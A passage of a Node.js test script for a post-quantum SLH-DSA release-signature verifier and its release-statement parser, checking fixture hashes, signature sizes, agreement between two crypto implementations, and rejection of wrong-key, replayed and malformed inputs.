#!/usr/bin/env node
/**
 * The gate on scripts/verify-pq-signature.mjs, the section 11.4 verifier for
 * the post-quantum release signature, and on scripts/pq-statement.mjs, the
 * release statement it checks (docs/PQ-RELEASE-SIGNATURE.md, sections 5.2, 7
 * and 11).
 *
 * A signature verifier is only as good as the inputs it has been seen to
 * refuse. Accepting the good vector proves almost nothing: a verifier that
 * returns true passes that check. So most of this file is rejections, and each
 * rejection asserts three things: the exit status, that the output is exactly
 * one line, and a fragment of that line naming the reason. The reason matters
 * because the verifier has layers. Without it, removing one check can be
 * masked by a later one failing for a different reason, and the test would
 * keep passing on a hole. For the 11.4 verifier the fragment is the step that
 * failed, for the same reason.
 *
 * Every vector the rejections depend on is first shown to be genuine. The
 * second key's signature, the attacker key's signature, the replayed older
 * statement's signature, the SHAKE signature and the 128s signature are
 * verified under their own keys directly with the library, so "rejected under
 * key A" cannot be passing because the vector was garbage to begin with.
 *
 * Two signature implementations. `@noble/post-quantum` is the one the
 * verifier uses. Node's own `crypto.verify`, which reaches the OpenSSL 3.5
 * bundled with Node 22, is the second, and the two are required to agree on
 * every accept and on every reject. If this Node cannot verify SLH-DSA, that
 * half prints SKIP lines and a count at the end; it never passes silently.
 *
 * The CLI is driven as a subprocess, because the exit status is the contract
 * a release workflow will read. The exported functions are called as well,
 * because the workflow may import them rather than spawn them. Sigstore's
 * check needs a network, so the library takes it as an injected function and
 * these tests pass stubs; the policy the real one applies is tested on its
 * own.
 *
 * No network, no OpenSSL binary. The fixtures are throwaway-key vectors in
 * scripts/fixtures/pq/, hashed against their own SHA256SUMS.
 */
import { spawnSync } from 'node:child_process';
import { createHash, createPublicKey, randomBytes, verify as nodeCryptoVerify } from 'node:crypto';
import { gzipSync } from 'node:zlib';
import { mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { slh_dsa_sha2_128s, slh_dsa_sha2_256s, slh_dsa_shake_256s } from '@noble/post-quantum/slh-dsa.js';
import {
  DEFAULT_REPOSITORY,
  MalformedInput,
  SIGSTORE_ISSUER,
  WEAKER_RESULT,
  makeSigstoreVerifier,
  releaseIdentity,
  sigstorePolicy,
  verifyPqSignature,
  verifyRelease,
} from './verify-pq-signature.mjs';
import { DOMAIN_LABEL, StatementError, buildStatement, parseStatement, tarballName } from './pq-statement.mjs';
import {
  BUNDLE_BYTES,
  gz,
  makeKey,
  manifestOf,
  packRelease,
  releaseFiles,
  signRelease,
  tarDir,
  tarMember,
} from './release-tarball-testkit.mjs';
import { checkReleaseTarball } from './release-tarball.mjs';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
const CLI = join(ROOT, 'scripts', 'verify-pq-signature.mjs');
const STATEMENT_CLI = join(ROOT, 'scripts', 'pq-statement.mjs');
const FIXTURES = join(ROOT, 'scripts', 'fixtures', 'pq');

let failures = 0;
let skips = 0;
function check(name, ok, detail) {
  if (ok) {
    console.log(`  ok   ${name}`);
  } else {
    failures++;
    console.log(`  FAIL ${name}${detail ? `\n         ${detail}` : ''}`);
  }
}
function skip(name, why) {
  skips++;
  console.log(`  SKIP ${name} (${why})`);
}

const sha256 = (bytes) => createHash('sha256').update(bytes).digest('hex');
/** What `fn` returns or the error it threw, so a refused genuine input fails one check and does not crash the file. */
const ranGuarded = (fn) => {
  try {
    return fn();
  } catch (error) {
    return error;
  }
};
const fixture = (name) => join(FIXTURES, name);
const readFixture = (name) => readFileSync(fixture(name));

// ---- 1. The fixtures are the ones that were committed ----

console.log('Fixtures\n');

// Every vector the test uses. A new fixture is added here as well as to
// SHA256SUMS, so one that silently stopped being listed would stop the test.
const EXPECTED_FIXTURES = [
  'manifest.txt',
  'slhdsa-sha2-128s.pub.pem',
  'slhdsa-sha2-128s.sig',
  'slhdsa-sha2-256s-a.pub.pem',
  'slhdsa-sha2-256s-a.sig',
  'slhdsa-sha2-256s-b.pub.pem',
  'slhdsa-sha2-256s-b.sig',
  // Release-statement vectors (section 11).
  'release-v9.9.9-SHA256SUMS.txt',
  'keymaker-v9.9.9.tar.gz',
  'release-v9.9.9.statement',
  'slhdsa-sha2-256s-c.pub.pem',
  'release-v9.9.9.statement.c.slhdsa',
  'slhdsa-sha2-256s-d.pub.pem',
  'release-v9.9.9.statement.d.slhdsa',
  'release-v9.9.8-SHA256SUMS.txt',
  'keymaker-v9.9.8.tar.gz',
  'release-v9.9.8.statement',
  'release-v9.9.8.statement.c.slhdsa',
  'slhdsa-shake-256s-e.pub.pem',
  'release-v9.9.9.statement.e-shake.slhdsa',
  // The frozen full-success vector: a real GNU tar tarball that passes step 8.
  'release-v9.9.7-SHA256SUMS.txt',
  'keymaker-v9.9.7.tar.gz',
  'release-v9.9.7.statement',
  'slhdsa-sha2-256s-f.pub.pem',
  'release-v9.9.7.statement.f.slhdsa',
];
const NOT_FIXTURES = new Set(['SHA256SUMS', 'README.md']);

const sums = new Map();
let sumsParsed = true;
for (const line of readFixture('SHA256SUMS').toString('utf8').split('\n')) {
  if (line === '') continue;
  const m = /^([0-9a-f]{64}) {2}(\S+)$/.exec(line);
  if (!m || sums.has(m[2])) {
    sumsParsed = false;
    continue;
  }
  sums.set(m[2], m[1]);
}
check('SHA256SUMS parses, one line per file, no duplicates', sumsParsed);

const present = readdirSync(FIXTURES).filter((n) => !NOT_FIXTURES.has(n)).sort();
const listed = [...sums.keys()].sort();
check(
  'every file in scripts/fixtures/pq is listed in SHA256SUMS, and nothing else is',
  JSON.stringify(present) === JSON.stringify(listed),
  `present: ${present.join(', ')}\n         listed:  ${listed.join(', ')}`
);
check(
  'SHA256SUMS lists exactly the vectors this test uses',
  JSON.stringify(listed) === JSON.stringify([...EXPECTED_FIXTURES].sort()),
  `listed: ${listed.join(', ')}`
);
for (const name of listed) {
  let actual = null;
  try {
    actual = sha256(readFixture(name));
  } catch {
    // reported below as a mismatch
  }
  check(`${name} matches its SHA256SUMS line`, actual === sums.get(name), `got ${actual}`);
}

// ---- 2. Sizes, against real output (design note section 3) ----

console.log('\nSizes\n');

/** Raw key bytes from a PEM SPKI, decoded here independently of the verifier. */
function rawKeyFromPem(pem, keyBytes) {
  const der = pemToDer(pem);
  return { der, key: der.subarray(der.length - keyBytes) };
}
function pemToDer(pem) {
  return Buffer.from(pem.toString('utf8').replace(/-----[A-Z ]+-----/g, '').replace(/\s+/g, ''), 'base64');
}

const MANIFEST = readFixture('manifest.txt');
const PEM_A = readFixture('slhdsa-sha2-256s-a.pub.pem');
const PEM_B = readFixture('slhdsa-sha2-256s-b.pub.pem');
const PEM_128S = readFixture('slhdsa-sha2-128s.pub.pem');
const SIG_A = readFixture('slhdsa-sha2-256s-a.sig');
const SIG_B = readFixture('slhdsa-sha2-256s-b.sig');
const SIG_128S = readFixture('slhdsa-sha2-128s.sig');
const A = rawKeyFromPem(PEM_A, 64);
const B = rawKeyFromPem(PEM_B, 64);
const K128 = rawKeyFromPem(PEM_128S, 32);

// Release-statement vectors.
const ST9 = readFixture('release-v9.9.9.statement');
const ST8 = readFixture('release-v9.9.8.statement');
const MAN9 = readFixture('release-v9.9.9-SHA256SUMS.txt');
const MAN8 = readFixture('release-v9.9.8-SHA256SUMS.txt');
const TAR9 = readFixture('keymaker-v9.9.9.tar.gz');
const TAR8 = readFixture('keymaker-v9.9.8.tar.gz');
const PEM_C = readFixture('slhdsa-sha2-256s-c.pub.pem');
const PEM_D = readFixture('slhdsa-sha2-256s-d.pub.pem');
const PEM_E = readFixture('slhdsa-shake-256s-e.pub.pem');
const SIG_C9 = readFixture('release-v9.9.9.statement.c.slhdsa');
const SIG_D9 = readFixture('release-v9.9.9.statement.d.slhdsa');
const SIG_C8 = readFixture('release-v9.9.8.statement.c.slhdsa');
const SIG_E9 = readFixture('release-v9.9.9.statement.e-shake.slhdsa');
const C = rawKeyFromPem(PEM_C, 64);
const D = rawKeyFromPem(PEM_D, 64);
const E = rawKeyFromPem(PEM_E, 64);
const FP_C = sha256(C.der);
const FP_D = sha256(D.der);

check('SLH-DSA-SHA2-256s signature is 29,792 bytes', SIG_A.length === 29792 && SIG_B.length === 29792);
check('SLH-DSA-SHA2-128s signature is 7,856 bytes', SIG_128S.length === 7856);
check('SLH-DSA-SHA2-256s SubjectPublicKeyInfo is 82 bytes (64-byte key)', A.der.length === 82 && B.der.length === 82);
check('SLH-DSA-SHA2-128s SubjectPublicKeyInfo is 50 bytes (32-byte key)', K128.der.length === 50);
check(
  'the library agrees on those sizes',
  slh_dsa_sha2_256s.lengths.publicKey === 64 &&
    slh_dsa_sha2_256s.lengths.signature === 29792 &&
    slh_dsa_sha2_128s.lengths.publicKey === 32 &&
    slh_dsa_sha2_128s.lengths.signature === 7856
);
check(
  'statement signatures C, D and C-over-v9.9.8 are 29,792 bytes',
  SIG_C9.length === 29792 && SIG_D9.length === 29792 && SIG_C8.length === 29792
);
check(
  'the SHAKE-256s signature is also 29,792 bytes, so only the parameter set differs',
  SIG_E9.length === 29792 && slh_dsa_shake_256s.lengths.signature === 29792
);
check('keys C, D and E are 82-byte SubjectPublicKeyInfos', C.der.length === 82 && D.der.length === 82 && E.der.length === 82);
check('keys C and D are different keys', FP_C !== FP_D);

// ---- 3. The vectors the rejections rely on are genuine ----

console.log('\nPositive controls (library called directly)\n');

check('key B signature verifies under key B', slh_dsa_sha2_256s.verify(SIG_B, MANIFEST, B.key));
check('128s signature verifies under the 128s key', slh_dsa_sha2_128s.verify(SIG_128S, MANIFEST, K128.key));
check('key A signature verifies under key A', slh_dsa_sha2_256s.verify(SIG_A, MANIFEST, A.key));
check('key C signature over the v9.9.9 statement verifies under key C', slh_dsa_sha2_256s.verify(SIG_C9, ST9, C.key));
check('attacker key D signature over the v9.9.9 statement verifies under key D', slh_dsa_sha2_256s.verify(SIG_D9, ST9, D.key));
check('key C signature over the older v9.9.8 statement verifies under key C', slh_dsa_sha2_256s.verify(SIG_C8, ST8, C.key));
check('SHAKE-256s signature verifies under SHAKE-256s key E', slh_dsa_shake_256s.verify(SIG_E9, ST9, E.key));

// ---- 4. Two signature implementations agree on every accept and reject ----

console.log('\nSecond implementation (node:crypto, OpenSSL bundled with Node)\n');

/** node:crypto's verdict, or null when this Node cannot verify SLH-DSA at all. */
function nodeVerdict(pem, message, signature) {
  try {
    return nodeCryptoVerify(null, message, createPublicKey(pem), signature);
  } catch {
    return false;
  }
}
let NODE_SLH_DSA = false;
let nodeWhy = '';
try {
  NODE_SLH_DSA = nodeCryptoVerify(null, MANIFEST, createPublicKey(PEM_A), SIG_A) === true;
  if (!NODE_SLH_DSA) nodeWhy = 'node:crypto loaded key A but did not accept its signature';
} catch (error) {
  nodeWhy = `node:crypto cannot verify SLH-DSA here: ${error instanceof Error ? error.message : String(error)}`;
}
console.log(
  `  Node ${process.versions.node}, OpenSSL ${process.versions.openssl}: ` +
    (NODE_SLH_DSA ? 'node:crypto verifies SLH-DSA' : `NO SLH-DSA (${nodeWhy})`)
);
if (!NODE_SLH_DSA) skip('node:crypto half of every agreement check below', nodeWhy);

function nobleVerdict(alg, rawKey, message, signature) {
  try {
    return alg.verify(new Uint8Array(signature), new Uint8Array(message), new Uint8Array(rawKey));
  } catch {
    return false;
  }
}

/** Both implementations must reach `expected`. */
function agree(name, { pem, rawKey, alg = slh_dsa_sha2_256s }, message, signature, expected) {
  const verb = expected ? 'accept' : 'reject';
  const noble = nobleVerdict(alg, rawKey, message, signature);
  check(`noble ${verb}s: ${name}`, noble === expected, `noble said ${noble}`);
  if (NODE_SLH_DSA) {
    const node = nodeVerdict(pem, message, signature);
    check(`node:crypto ${verb}s: ${name}`, node === expected, `node:crypto said ${node}`);
  }
}

const keyC = { pem: PEM_C, rawKey: C.key };
const flippedST9 = Buffer.from(ST9);
flippedST9[Math.floor(flippedST9.length / 2)] ^= 0x01;

agree('the good vector (C over the v9.9.9 statement)', keyC, ST9, SIG_C9, true);
agree('the older statement under C (genuine, for the replay control)', keyC, ST8, SIG_C8, true);
agree('D over the statement under D (genuine, for the attacker control)', { pem: PEM_D, rawKey: D.key }, ST9, SIG_D9, true);
agree('E over the statement under SHAKE key E (genuine)', { pem: PEM_E, rawKey: E.key, alg: slh_dsa_shake_256s }, ST9, SIG_E9, true);
agree('key A over manifest.txt', { pem: PEM_A, rawKey: A.key }, MANIFEST, SIG_A, true);
agree('the statement with one byte flipped', keyC, flippedST9, SIG_C9, false);
agree('the statement with a newline appended', keyC, Buffer.concat([ST9, Buffer.from('\n')]), SIG_C9, false);
agree('a second throwaway key D signature under C (wrong key)', keyC, ST9, SIG_D9, false);
agree('a truncated signature (last byte dropped)', keyC, ST9, SIG_C9.subarray(0, SIG_C9.length - 1), false);
agree('an extended signature (one byte appended)', keyC, ST9, Buffer.concat([SIG_C9, Buffer.from([0])]), false);
agree('a random 29,792-byte blob', keyC, ST9, randomBytes(29792), false);
agree('a same-length SHAKE-256s signature under the SHA2-256s key', keyC, ST9, SIG_E9, false);
agree('a 256f-sized (49,856-byte) blob', keyC, ST9, randomBytes(49856), false);
agree('key B signature over manifest.txt under key A', { pem: PEM_A, rawKey: A.key }, MANIFEST, SIG_B, false);
agree('the 128s signature under key A', { pem: PEM_A, rawKey: A.key }, MANIFEST, SIG_128S, false);
agree('the older statement signature over the v9.9.9 statement', keyC, ST9, SIG_C8, false);

// ---- 5. The release statement (section 11.1) ----

console.log('\nRelease statement\n');

// One fixed input whose bytes are written out by hand, not by the builder.
// Any other implementation built from section 11.1 must produce exactly these.
const FIXED_INPUT = {
  repository: '404SecNotFound/Keymaker-v2',
  tag: 'v1.2.3',
  commit: '0123456789abcdef0123456789abcdef01234567',
  sha256sumsSha256: '000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f',
  tarballSha256: 'f0e1d2c3b4a5968778695a4b3c2d1e0f00112233445566778899aabbccddeeff',
};
const FIXED_BYTES =
  'keymaker release statement v1\n' +
  'repository: 404SecNotFound/Keymaker-v2\n' +
  'tag: v1.2.3\n' +
  'commit: 0123456789abcdef0123456789abcdef01234567\n' +
  'sha256sums-sha256: 000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f\n' +
  'tarball-sha256: f0e1d2c3b4a5968778695a4b3c2d1e0f00112233445566778899aabbccddeeff\n';

// Guarded: a builder that throws must show up as a FAIL line naming the
// check, not as a traceback that hides which control bit.
const guardedBuild = (input) => {
  try {
    return buildStatement(input);
  } catch (error) {
    return Buffer.from(`builder threw: ${error}`);
  }
};
const built = guardedBuild(FIXED_INPUT);
check('the builder emits the hand-written bytes for the fixed input', built.equals(Buffer.from(FIXED_BYTES, 'latin1')), JSON.stringify(built.toString('latin1')));
check('the fixed statement is 295 bytes', built.length === 295 && FIXED_BYTES.length === 295, `got ${built.length}`);
check('the builder returns bytes', built instanceof Uint8Array);
let readBack = null;
try {
  readBack = parseStatement(built);
} catch (error) {
  readBack = String(error);
}
check('the reader returns the fixed input', JSON.stringify(readBack) === JSON.stringify(FIXED_INPUT), JSON.stringify(readBack));
check('line 1 is the domain label', DOMAIN_LABEL === 'keymaker release statement v1');

// The v9.9.9 fixture, also written out by hand.
const ST9_TEXT =
  'keymaker release statement v1\n' +
  'repository: 404SecNotFound/Keymaker-v2\n' +
  'tag: v9.9.9\n' +
  'commit: 9999999999999999999999999999999999999999\n' +
  `sha256sums-sha256: ${sha256(MAN9)}\n` +
  `tarball-sha256: ${sha256(TAR9)}\n`;
check('the v9.9.9 statement fixture is exactly the 11.1 text over its two files', ST9.equals(Buffer.from(ST9_TEXT, 'latin1')));
check(
  'the v9.9.9 fixture hashes are the ones written down',
  sha256(MAN9) === '559362fe945c1aed55ea94dd6b14e4a9d8ad532bb43bfc82cd84b77763ddcb93' &&
    sha256(TAR9) === 'a16a843bdc5b506ca46d3d1bd23070a6c9a4ab63550d4b5253d7dedfe3806a17'
);
for (const [tag, digit, st, man, tar] of [
  ['v9.9.9', '9', ST9, MAN9, TAR9],
  ['v9.9.8', '8', ST8, MAN8, TAR8],
]) {
  const rebuilt = guardedBuild({
    repository: DEFAULT_REPOSITORY,
    tag,
    commit: digit.repeat(40),
    sha256sumsSha256: sha256(man),
    tarballSha256: sha256(tar),
  });
  check(`the builder reproduces the ${tag} statement fixture byte for byte`, rebuilt.equals(st));
}

check('tarballName derives keymaker-<tag>.tar.gz', tarballName('v9.9.9') === 'keymaker-v9.9.9.tar.gz');
let tarballThrew = null;
try {
  tarballName('9.9.9');
} catch (error) {
  tarballThrew = error;
}
check('tarballName refuses a tag that is not vX.Y.Z', tarballThrew instanceof StatementError, String(tarballThrew));

// Boundaries that must be accepted, so the rules are not stricter than 11.1.
const lines = FIXED_BYTES.split('\n').slice(0, 6);
const withLine = (index, text) => {
  const copy = [...lines];
  copy[index] = text;
  return `${copy.join('\n')}\n`;
};
const accepts = (name, text) => {
  let error = null;
  try {
    parseStatement(Buffer.from(text, 'latin1'));
  } catch (e) {
    error = e;
  }
  check(`accepts ${name}`, error === null, String(error));
};
accepts('tag v0.0.0', withLine(2, 'tag: v0.0.0'));
accepts('tag v10.200.3000', withLine(2, 'tag: v10.200.3000'));
accepts('a repository with 100-character parts', withLine(1, `repository: ${'a'.repeat(100)}/${'b'.repeat(100)}`));
accepts('a repository using every allowed character', withLine(1, 'repository: A-z_0.9/x.y-Z_1'));

// Every malformed form section 11.1 lists, and the obvious neighbours. Each
// must be refused by the reader, and the fragment names the rule, so a rule
// that has been relaxed cannot hide behind a later one.
const rejects = (name, input, fragment) => {
  let error = null;
  try {
    parseStatement(typeof input === 'string' ? Buffer.from(input, 'latin1') : input);
  } catch (e) {
    error = e;
  }
  check(
    `rejects ${name}`,
    error instanceof StatementError && error.message.includes(fragment),
    `want StatementError containing ${JSON.stringify(fragment)}, got ${error}`
  );
};

rejects('a seventh line', `${FIXED_BYTES}extra: x\n`, 'has 7 lines');
rejects('a seventh line repeating a field', `${FIXED_BYTES}${lines[5]}\n`, 'has 7 lines');
rejects('a missing final LF', FIXED_BYTES.slice(0, -1), 'does not end with LF');
rejects('bytes after the last LF', `${FIXED_BYTES}x`, 'does not end with LF');
rejects('a trailing blank line', `${FIXED_BYTES}\n`, 'blank line');
rejects('a blank line between fields', FIXED_BYTES.replace('\ntag:', '\n\ntag:'), 'blank line');
rejects('a leading blank line', `\n${FIXED_BYTES}`, 'blank line');
rejects('five lines (tarball-sha256 missing)', `${lines.slice(0, 5).join('\n')}\n`, 'has 5 lines');
rejects('a duplicated field (tag twice, commit missing)', withLine(3, lines[2]), 'duplicated or out of order');
rejects(
  'two fields swapped (commit before tag)',
  `${[lines[0], lines[1], lines[3], lines[2], lines[4], lines[5]].join('\n')}\n`,
  'duplicated or out of order'
);
rejects(
  'the two hashes swapped',
  `${[lines[0], lines[1], lines[2], lines[3], lines[5], lines[4]].join('\n')}\n`,
  'duplicated or out of order'
);
rejects('uppercase hex in the commit', withLine(3, lines[3].replace('abcdef', 'ABCDEF')), 'line 4: commit must be 40 lowercase hex');
rejects('uppercase hex in sha256sums-sha256', withLine(4, lines[4].replace('0a0b', '0A0B')), 'line 5: sha256sums-sha256 must be 64 lowercase hex');
rejects('uppercase hex in tarball-sha256', withLine(5, lines[5].replace('aabb', 'AABB')), 'line 6: tarball-sha256 must be 64 lowercase hex');
rejects('a tab after a colon', withLine(2, 'tag:\tv1.2.3'), 'a tab (0x09)');
rejects('a tab at the end of a line', withLine(2, 'tag: v1.2.3\t'), 'a tab (0x09)');
rejects('two spaces after a colon', withLine(2, 'tag:  v1.2.3'), 'line 3: tag must be');
rejects('no space after a colon', withLine(2, 'tag:v1.2.3'), 'colon and exactly one space');
rejects('a space before a colon', withLine(2, 'tag : v1.2.3'), 'not the tag field');
rejects('a trailing space after a value', withLine(2, 'tag: v1.2.3 '), 'line 3: tag must be');
rejects('a leading space on a line', withLine(2, ' tag: v1.2.3'), 'not the tag field');
rejects('an empty value', withLine(2, 'tag: '), 'line 3: tag must be');
rejects('an uppercase field name', withLine(2, 'Tag: v1.2.3'), 'not the tag field');
rejects('CRLF line endings', FIXED_BYTES.replace(/\n/g, '\r\n'), 'a CR (0x0d)');
rejects('a lone CR at the end', `${FIXED_BYTES.slice(0, -1)}\r\n`, 'a CR (0x0d)');
rejects('a byte order mark', Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), built]), 'byte order mark');
rejects('a non-ASCII byte (0xe9)', Buffer.from(withLine(1, 'repository: café/x'), 'latin1'), 'byte 0xe9');
rejects('a DEL byte (0x7f)', withLine(1, 'repository: a\x7f/b'), 'byte 0x7f');
rejects('a NUL byte', withLine(1, 'repository: a\x00/b'), 'byte 0x00');
rejects('a different domain label', withLine(0, 'keymaker release statement v2'), 'line 1 is not the domain label');
rejects('a capitalised domain label', withLine(0, 'Keymaker release statement v1'), 'line 1 is not the domain label');
rejects('a domain label with a trailing space', withLine(0, 'keymaker release statement v1 '), 'line 1 is not the domain label');
rejects('no domain label (the field lines alone, plus one)', `${[...lines.slice(1), lines[1]].join('\n')}\n`, 'line 1 is not the domain label');
rejects('a tag with a leading zero (v01.2.3)', withLine(2, 'tag: v01.2.3'), 'line 3: tag must be');
rejects('a tag with a leading zero (v1.02.3)', withLine(2, 'tag: v1.02.3'), 'line 3: tag must be');
rejects('a tag with a leading zero (v1.2.03)', withLine(2, 'tag: v1.2.03'), 'line 3: tag must be');
rejects('a tag "v00.0.0"', withLine(2, 'tag: v00.0.0'), 'line 3: tag must be');
rejects('a tag without the v', withLine(2, 'tag: 1.2.3'), 'line 3: tag must be');
rejects('a tag with an uppercase V', withLine(2, 'tag: V1.2.3'), 'line 3: tag must be');
rejects('a tag with two numbers', withLine(2, 'tag: v1.2'), 'line 3: tag must be');
rejects('a tag with four numbers', withLine(2, 'tag: v1.2.3.4'), 'line 3: tag must be');
rejects('a tag with a suffix', withLine(2, 'tag: v1.2.3-rc1'), 'line 3: tag must be');
rejects('a repository with no slash', withLine(1, 'repository: Keymaker-v2'), 'line 2: repository must be');
rejects('a repository with two slashes', withLine(1, 'repository: a/b/c'), 'line 2: repository must be');
rejects('a repository with an empty owner', withLine(1, 'repository: /b'), 'line 2: repository must be');
rejects('a repository with an empty name', withLine(1, 'repository: a/'), 'line 2: repository must be');
rejects('a repository that is only a slash', withLine(1, 'repository: /'), 'line 2: repository must be');
rejects('a repository with a 101-character name', withLine(1, `repository: a/${'b'.repeat(101)}`), 'line 2: repository must be');
rejects('a repository with a 101-character part', withLine(1, `repository: ${'a'.repeat(101)}/b`), 'line 2: repository must be');
rejects('a repository with a disallowed character', withLine(1, 'repository: a+b/c'), 'line 2: repository must be');
rejects('a repository with a space', withLine(1, 'repository: a b/c'), 'line 2: repository must be');
rejects('a 39-digit commit', withLine(3, `commit: ${'a'.repeat(39)}`), 'line 4: commit must be');
rejects('a 41-digit commit', withLine(3, `commit: ${'a'.repeat(41)}`), 'line 4: commit must be');
rejects('a 64-digit commit (SHA-256 object format)', withLine(3, `commit: ${'a'.repeat(64)}`), 'line 4: commit must be');
rejects('a non-hex commit', withLine(3, `commit: ${'g'.repeat(40)}`), 'line 4: commit must be');
rejects('a 63-digit hash', withLine(4, `sha256sums-sha256: ${'a'.repeat(63)}`), 'line 5: sha256sums-sha256 must be');
rejects('a 65-digit hash', withLine(5, `tarball-sha256: ${'a'.repeat(65)}`), 'line 6: tarball-sha256 must be');
rejects('an empty statement', Buffer.alloc(0), 'statement is empty');

// The parser's string guard: the helper above turns strings into bytes, so
// the string case is exercised directly.
let stringThrew = null;
try {
  parseStatement(FIXED_BYTES);
} catch (error) {
  stringThrew = error;
}
check('parseStatement refuses a JavaScript string (it must see the bytes)', stringThrew instanceof StatementError, String(stringThrew));

// The builder refuses every invalid field rather than correcting it.
const refusesToBuild = (name, input, fragment) => {
  let error = null;
  try {
    buildStatement(input);
  } catch (e) {
    error = e;
  }
  check(
    `builder refuses ${name}`,
    error instanceof StatementError && error.message.includes(fragment),
    `want StatementError containing ${JSON.stringify(fragment)}, got ${error}`
  );
};
const withField = (key, value) => ({ ...FIXED_INPUT, [key]: value });
refusesToBuild('a repository with no slash', withField('repository', 'Keymaker-v2'), 'repository must be');
refusesToBuild('a repository with a space', withField('repository', 'a b/c'), 'repository must be');
refusesToBuild('a repository with an empty name', withField('repository', 'a/'), 'repository must be');
refusesToBuild('a tag with a leading zero', withField('tag', 'v1.02.3'), 'tag must be');
refusesToBuild('a tag without the v', withField('tag', '1.2.3'), 'tag must be');
refusesToBuild('a tag with a trailing LF', withField('tag', 'v1.2.3\n'), 'tag must be');
refusesToBuild('an uppercase commit', withField('commit', FIXED_INPUT.commit.toUpperCase()), 'commit must be');
refusesToBuild('a short commit', withField('commit', '0123456'), 'commit must be');
refusesToBuild('an uppercase sha256sums hash', withField('sha256sumsSha256', FIXED_INPUT.sha256sumsSha256.toUpperCase()), 'sha256sumsSha256 must be');
refusesToBuild('a 63-digit tarball hash', withField('tarballSha256', 'a'.repeat(63)), 'tarballSha256 must be');
refusesToBuild('a hash with a trailing space', withField('tarballSha256', `${'a'.repeat(64)} `), 'tarballSha256 must be');
refusesToBuild('a number in place of a string', withField('commit', 12345), 'commit must be a string');
refusesToBuild('raw digest bytes in place of hex', withField('sha256sumsSha256', Buffer.alloc(32)), 'sha256sumsSha256 must be a string');
const { tag: _droppedTag, ...noTag } = FIXED_INPUT;
refusesToBuild('a missing field', noTag, 'missing statement field tag');
refusesToBuild('an unknown extra field', { ...FIXED_INPUT, branch: 'main' }, 'unknown statement field');
refusesToBuild('a mistyped field name', { ...noTag, Tag: 'v1.2.3' }, 'unknown statement field');
refusesToBuild('null', null, 'must be an object');

// ---- 6. The 11.4 verifier, as a library, with stub Sigstore verifiers ----

console.log('\nRelease verifier (library, Sigstore stubbed)\n');

const sigstoreCalls = [];
const acceptingSigstore = async (args) => {
  sigstoreCalls.push(args);
  return true;
};
const rejectingSigstore = async () => {
  throw new Error('stub: certificate identity error');
};
const BUNDLE = Buffer.from('{"stub":"bundle"}');

// The fixture tarballs are two lines of text, so they cannot get past the
// tarball half of step 8 (the verifier now reads the tarball), and key C's
// secret key is gone, so a real tarball cannot be signed for. Every test that
// must get past step 8 therefore uses a release made here: a real tar.gz of a
// small site, a SHA256SUMS over it, and a statement signed by a throwaway key
// that lives in this process's memory. The fixture vectors keep serving every
// control that fails at steps 1 to 8.
const R = makeKey();
const REL_FILES = releaseFiles();
const REL_MANIFEST = manifestOf(REL_FILES);
/** Sign a statement over the genuine manifest and `tarball`, with the throwaway key. */
const relFor = (tarball) => ({
  ...signRelease({ key: R, manifest: REL_MANIFEST, tarball }),
  tarball,
  manifest: REL_MANIFEST,
  publicKeyPem: R.pem,
  expectedFingerprint: R.fingerprint,
});
// The layout release.yml packs, SHA256SUMS.sigstore included (the stub bundle
// below), and the same release without that member, for the tests that hand
// the verifier some other bundle.
const REL = relFor(packRelease({ files: REL_FILES, manifest: REL_MANIFEST, bundle: Buffer.from('{"stub":"bundle"}') }));
const REL_NB = relFor(packRelease({ files: REL_FILES, manifest: REL_MANIFEST, bundle: null }));

const GOOD = {
  statement: ST9,
  signature: SIG_C9,
  publicKeyPem: PEM_C.toString('latin1'),
  expectedFingerprint: FP_C,
  expectedTag: 'v9.9.9',
  expectedRepository: DEFAULT_REPOSITORY,
  manifest: MAN9,
  tarball: TAR9,
  sigstoreBundle: BUNDLE,
  verifySigstore: acceptingSigstore,
};

// No step-3 failure may show a statement field as fact.
const STATEMENT_VALUES = ['9'.repeat(40), sha256(MAN9), sha256(TAR9)];

/**
 * verifyRelease, guarded: a throw becomes a result that fails every shape
 * check, so a broken verifier prints FAIL lines rather than a traceback.
 */
async function safeRelease(input) {
  try {
    return await verifyRelease(input);
  } catch (error) {
    return { exitCode: -1, kind: 'THREW', step: null, line: `verifyRelease threw: ${error}`, fields: null };
  }
}

/** Run verifyRelease and require exit, kind and step, plus a fragment. */
async function expectRelease(name, overrides, { exitCode, kind, step, fragment }) {
  const r = await safeRelease({ ...GOOD, ...overrides });
  const okShape =
    r.exitCode === exitCode &&
    r.kind === kind &&
    r.step === step &&
    r.line.startsWith(`verify-pq: ${kind},`) &&
    !r.line.includes('\n') &&
    (fragment === undefined || r.line.includes(fragment)) &&
    (exitCode === 0) === (r.fields !== null);
  check(name, okShape, `got exit ${r.exitCode} ${r.kind} step ${r.step}, want exit ${exitCode} ${kind} step ${step} ${JSON.stringify(fragment ?? '')}:\n         ${r.line}`);
  if (step === 3 || step === 2 || step === 1) {
    check(`  and it does not show a statement field (${name})`, !STATEMENT_VALUES.some((v) => r.line.includes(v)), r.line);
  }
  return r;
}

/** expectRelease on the generated release, for the tests that reach step 8 or 9. */
const expectRel = (name, overrides, expected) => expectRelease(name, { ...REL, ...overrides }, expected);

const goodRun = await expectRel('the good vector passes all nine steps with an accepting Sigstore stub', {}, {
  exitCode: 0,
  kind: 'OK',
  step: 9,
  fragment: 'all 9 steps passed',
});
check('the OK line names the fingerprint, the tag and the commit', goodRun.line.includes(R.fingerprint) && goodRun.line.includes('v9.9.9') && goodRun.line.includes('9'.repeat(40)));
check('the OK line says what a pass covers', goodRun.line.includes('not the deployed site'));
check(
  'the OK line says which regular files the tarball holds',
  goodRun.line.includes(`the tarball's regular files are the ${REL_FILES.size} files of SHA256SUMS`),
  goodRun.line
);
check('the OK result carries the parsed statement', goodRun.fields?.tag === 'v9.9.9' && goodRun.fields?.commit === '9'.repeat(40));
const call = sigstoreCalls[0];
check('the Sigstore step was called exactly once', sigstoreCalls.length === 1, `${sigstoreCalls.length} calls`);
check(
  'the Sigstore step is asked about SHA256SUMS (not the statement) with the bundle as parsed JSON',
